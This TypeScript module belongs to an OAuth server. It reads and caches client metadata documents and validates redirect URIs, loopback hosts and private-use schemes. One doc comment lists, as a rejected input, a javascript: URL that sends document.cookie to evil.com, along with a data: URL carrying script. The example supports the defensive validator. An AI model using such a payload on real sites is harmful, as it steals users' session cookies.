import { msOf, type OAuthClientId, safe } from "@xhire/common";
import { z } from "zod";

/**
 * The apps asking to act as a user, each described by its Client ID Metadata Document: JSON at the
 * address that is its client_id, naming the app and listing where it may send the user back. The
 * consent page reads it for anyone, signed in or not, so each read is limited, and kept a while.
 *
 *   GET https://chatgpt.com/oauth/client.json
 *   → { "client_id": "https://chatgpt.com/oauth/client.json", "client_name": "ChatGPT",
 *       "redirect_uris": ["https://chatgpt.com/connector_platform_oauth_redirect"], … }
 */

/** How long the app's server has to send its document. */
const FETCH_TIMEOUT_MS = msOf("5s");

/** The largest document we read, in bytes: the 5 KB the spec suggests as a bound. */
const MAX_DOCUMENT_BYTES = 5_000;

/**
 * The hosts a native app's redirect may use over http, on a port of its own each time (RFC 8252
 * §7.3): the machine itself, never one across the network.
 */
const LOOPBACK_HOSTS = ["localhost", "127.0.0.1", "[::1]"];

/**
 * A native app's private-use URI scheme, a domain it owns written backwards (RFC 8252 §7.1), as
 * URL gives a protocol: lower case, with its colon. A scheme with no dot is never one, which leaves
 * out every scheme a browser runs or reads itself:
 *   "com.example.app:" → matches;  "javascript:", "data:", "vbscript:", "file:", "blob:" → none
 */
const PRIVATE_USE_SCHEME = /^[a-z][a-z0-9+-]*(\.[a-z0-9+-]+)+:$/u;

/**
 * Whether an app may send the user back to this address: https anywhere, http only to the machine
 * itself, where a native app listens (RFC 8252 §7.3), or a native app's private-use scheme (§7.1);
 * never with a fragment (RFC 6749 §3.1.2). The consent page sends the browser there from our
 * origin, so any other scheme could run script as us, or send the code across the network in the
 * clear:
 *   "https://claude.ai/api/mcp/auth_callback", "http://127.0.0.1:3118/callback",
 *   "com.example.app:/oauth" → true
 *   "javascript:fetch('//evil.com/'+document.cookie)//", "data:text/html,<script>…",
 *   "http://evil.com/callback", "https://claude.ai/callback#x", "not a url" → false
 */
export function isSafeRedirect(uri: string): boolean {
	const url = URL.parse(uri);
	if (url === null || url.hash !== "") return false;
	if (url.protocol === "https:") return true;
	if (url.protocol === "http:") return LOOPBACK_HOSTS.includes(url.hostname);
	return PRIVATE_USE_SCHEME.test(url.protocol);
}

/** An address an app may send the user back to (isSafeRedirect). */
export const RedirectUriSchema = z.string().refine(isSafeRedirect);

/**
 * The fields we read; a document has many more, which are left out rather than refused. A document
 * listing one unsafe redirect is refused whole: it is no honest app's.
 */
const ClientDocumentSchema = z.object({
	client_id: z.string(),
	/** A name we can't show, blank or not text, is no name: "  " → undefined. */
	client_name: z.string().trim().min(1).optional().catch(undefined),
	redirect_uris: z.array(RedirectUriSchema).min(1),
	/**
	 * How the app proves itself at the token endpoint: as a public client, by its PKCE verifier
	 * alone, which is all we take (metadata.ts). A secret in a document anyone can read is none
	 * (the draft's §4.1), and a key we never check would only seem to protect it:
	 *   absent, "none" → taken;  "client_secret_basic", "client_secret_post", "private_key_jwt" → refused
	 */
	token_endpoint_auth_method: z.literal("none").optional(),
	/** The secret itself, published: refused whatever it is. */
	client_secret: z.never().optional(),
});

/** An app, as the consent page shows it: named as it names itself, or by its host when it does not. */
export type OAuthClient = {
	id: OAuthClientId;
	name: string;
	/** Where its document is served, which the user can trust over the name: "chatgpt.com". */
	host: string;
	redirectUris: string[];
};

/** How long a document is kept when its server says nothing about caching it. */
const DEFAULT_CACHE_MS = msOf("5m");

/** The longest a document is kept, whatever its server says, so a change to it shows soon. */
const MAX_CACHE_MS = msOf("10m");

/** The most apps kept at once in an isolate; past it, the one kept longest ago goes. */
const MAX_KEPT_CLIENTS = 100;

/** Cache-Control's directive giving how long a response may be kept, in seconds: "max-age=60". */
const MAX_AGE = "max-age=";

/** An app read from its document, and when the copy stops being used, in milliseconds. */
type KeptClient = { client: OAuthClient; expiresAt: number };

/**
 * The apps read lately, by client_id, in this isolate's memory, the one kept longest ago first: a
 * consent page and its Allow, or many users connecting ChatGPT, read its document once.
 */
const clientById = new Map<OAuthClientId, KeptClient>();

/**
 * The app its document describes, read again only once the copy kept here runs out (clientById).
 * Null when its client_id breaks the draft's rules or is on our origin (isClientIdUrl), when
 * `allowFetch` refuses one more read, or when the document can't be read in 5 seconds, is over
 * 5 KB, is not one, or names another client_id.
 */
export async function fetchClient({
	id,
	origin,
	allowFetch,
}: {
	id: OAuthClientId;
	/** Us: "https://xhire.net". */
	origin: string;
	/** Whether we may read one more document for whoever asks (auth/limit.ts); a copy kept needs none. */
	allowFetch(): Promise<boolean>;
}): Promise<OAuthClient | null> {
	if (!isClientIdUrl({ id, origin })) return null;

	/** A copy still kept is the app, with nothing read and nothing counted. */
	const kept = clientById.get(id);
	if (kept !== undefined && kept.expiresAt > Date.now()) return kept.client;

	/** Otherwise its document, read if the limit allows, and kept as long as its server says. */
	const allowed = await allowFetch();
	if (!allowed) return null;
	const read = await safe(readDocument(id));
	if (read.errored()) return null;
	const client = toClient({ id, json: read.unwrap().json });
	if (client === null) return null;
	keepClient({ client, lifetime: read.unwrap().lifetime });
	return client;
}

/**
 * Whether an https address may name an app, by the Client ID Metadata Document draft's rules (§3):
 * a path to its document, no user or password, no fragment, a host by name, never an IP address,
 * and written as URL writes it, so with no "." or ".." segment to resolve. Our own origin is
 * refused too: what it serves is ours, never an app's.
 *   "https://chatgpt.com/oauth/client.json", "https://claude.ai/oauth/claude-code-client-metadata"
 *     → true
 *   "https://chatgpt.com/", "https://galal:pw@chatgpt.com/c.json", "https://chatgpt.com/c.json#a",
 *   "https://203.0.113.7/c.json", "https://[2001:db8::1]/c.json", "https://chatgpt.com/a/../c.json",
 *   "https://xhire.net/client.json", for us at https://xhire.net → false
 */
function isClientIdUrl({ id, origin }: { id: OAuthClientId; origin: string }): boolean {
	const url = new URL(id);
	return (
		url.href === id &&
		url.pathname !== "/" &&
		url.username === "" &&
		url.password === "" &&
		!id.includes("#") &&
		!isIpAddress(url.hostname) &&
		url.origin !== new URL(origin).origin
	);
}

/**
 * Whether a URL's hostname is an IP address, as URL writes one: IPv6 in brackets, IPv4 dotted,
 * however it was typed ("https://2130706433/" has the hostname "127.0.0.1"):
 *   "[2001:db8::1]", "203.0.113.7" → true;  "chatgpt.com" → false
 */
function isIpAddress(hostname: string): boolean {
	return hostname.startsWith("[") || z.ipv4().safeParse(hostname).success;
}

/**
 * The app a document describes; null when it is not one, or names another client_id, as a document
 * copied from another app's would.
 */
function toClient({ id, json }: { id: OAuthClientId; json: unknown }): OAuthClient | null {
	const document = ClientDocumentSchema.safeParse(json);
	if (!document.success || document.data.client_id !== id) return null;

	const host = new URL(id).host;
	return {
		id,
		name: document.data.client_name ?? host,
		host,
		redirectUris: document.data.redirect_uris,
	};
}

/**
 * Keeps the app for `lifetime` milliseconds from now, the latest kept, first dropping the one kept
 * longest ago when 100 are; a lifetime of 0 keeps nothing:
 *   lifetime 300,000 at 1761500000000 → kept until 1761500300000
 */
function keepClient({ client, lifetime }: { client: OAuthClient; lifetime: number }): void {
	if (lifetime === 0) return;
	clientById.delete(client.id);
	const oldest = clientById.keys().next();
	if (clientById.size >= MAX_KEPT_CLIENTS && oldest.done === false) clientById.delete(oldest.value);
	clientById.set(client.id, { client, expiresAt: Date.now() + lifetime });
}

/**
 * How long a response may be kept, in milliseconds, from its Cache-Control: its max-age, up to 10
 * minutes; nothing when it asks not to be kept or gives a max-age we can't read; 5 minutes when it
 * says nothing of how long:
 *   "max-age=60" → 60,000;  "public, max-age=86400" → 600,000, the 10 minutes
 *   "no-store", "No-Cache", "max-age=0", "max-age=soon" → 0
 *   null, "public" → 300,000
 */
function lifetimeOf(cacheControl: string | null): number {
	if (cacheControl === null) return DEFAULT_CACHE_MS;
	const directives = cacheControl.split(",").map((directive) => directive.trim().toLowerCase());
	if (directives.includes("no-store") || directives.includes("no-cache")) return 0;

	const maxAge = directives.find((directive) => directive.startsWith(MAX_AGE));
	if (maxAge === undefined) return DEFAULT_CACHE_MS;
	const seconds = Number(maxAge.slice(MAX_AGE.length));
	if (!Number.isSafeInteger(seconds) || seconds < 0) return 0;
	return Math.min(seconds * msOf("1s"), MAX_CACHE_MS);
}

/** A document read: its JSON, and how long it may be kept, in milliseconds (lifetimeOf). */
type ReadDocument = { json: unknown; lifetime: number };

/**
 * The document as JSON; throws when it takes over 5 seconds, answers a status outside 2xx or a
 * redirect, which is never followed, or is empty, over 5 KB or not JSON.
 */
async function readDocument(id: OAuthClientId): Promise<ReadDocument> {
	const response = await fetch(id, {
		redirect: "manual",
		signal: AbortSignal.timeout(FETCH_TIMEOUT_MS),
	});
	if (!response.ok) throw new Error(`${id} answered HTTP ${response.status}`);
	if (response.body === null) throw new Error(`${id} sent no document`);

	/** A size the server owns up to is refused before a byte is read: "Content-Length: 6000". */
	const declared = response.headers.get("content-length");
	if (declared !== null && Number(declared) > MAX_DOCUMENT_BYTES)
		throw new Error(`${id} is over 5 KB`);

	/** Any other is cut off as it arrives, past 5 KB, so a server can't send us more than it said. */
	const capped = response.body.pipeThrough(capBytes(MAX_DOCUMENT_BYTES));
	return {
		json: JSON.parse(await new Response(capped).text()),
		lifetime: lifetimeOf(response.headers.get("cache-control")),
	};
}

/**
 * A stream that passes bytes on until more than `max` have come, then fails, which fails the read
 * and cancels the rest: its count is of bytes, not characters, so "é" counts 2.
 *   max 5,000, chunks of 4,096 and 1,000 bytes → fails on the second (4,096 + 1,000 = 5,096)
 *   max 5,000, one chunk of 5,000 bytes        → passed on whole
 */
function capBytes(max: number): TransformStream<Uint8Array, Uint8Array> {
	let total = 0;
	return new TransformStream({
		transform(chunk, controller) {
			total += chunk.byteLength;
			if (total > max) {
				controller.error(new Error(`Over ${max} bytes`));
				return;
			}
			controller.enqueue(chunk);
		},
	});
}

/**
 * Whether the app lists this address to send the user back to: as listed, or a loopback address
 * listed on any port, as a native app (Claude Code) listens on a new port each time:
 *   listed https://claude.ai/api/mcp/auth_callback, the same      → true
 *   listed http://localhost/callback, http://localhost:3118/callback → true
 *   listed https://chatgpt.com/a, https://chatgpt.com/b           → false
 */
export function isListedRedirect({
	client,
	redirectUri,
}: {
	client: OAuthClient;
	redirectUri: string;
}): boolean {
	return client.redirectUris.some(
		(listed) => listed === redirectUri || isSameLoopback({ listed, redirectUri }),
	);
}

/** Whether both are the same http loopback address but for the port. */
function isSameLoopback({ listed, redirectUri }: { listed: string; redirectUri: string }): boolean {
	const listedUrl = URL.parse(listed);
	const askedUrl = URL.parse(redirectUri);
	if (listedUrl === null || askedUrl === null) return false;
	return (
		listedUrl.protocol === "http:" &&
		LOOPBACK_HOSTS.includes(listedUrl.hostname) &&
		askedUrl.protocol === listedUrl.protocol &&
		askedUrl.hostname === listedUrl.hostname &&
		askedUrl.pathname === listedUrl.pathname &&
		askedUrl.search === listedUrl.search
	);
}
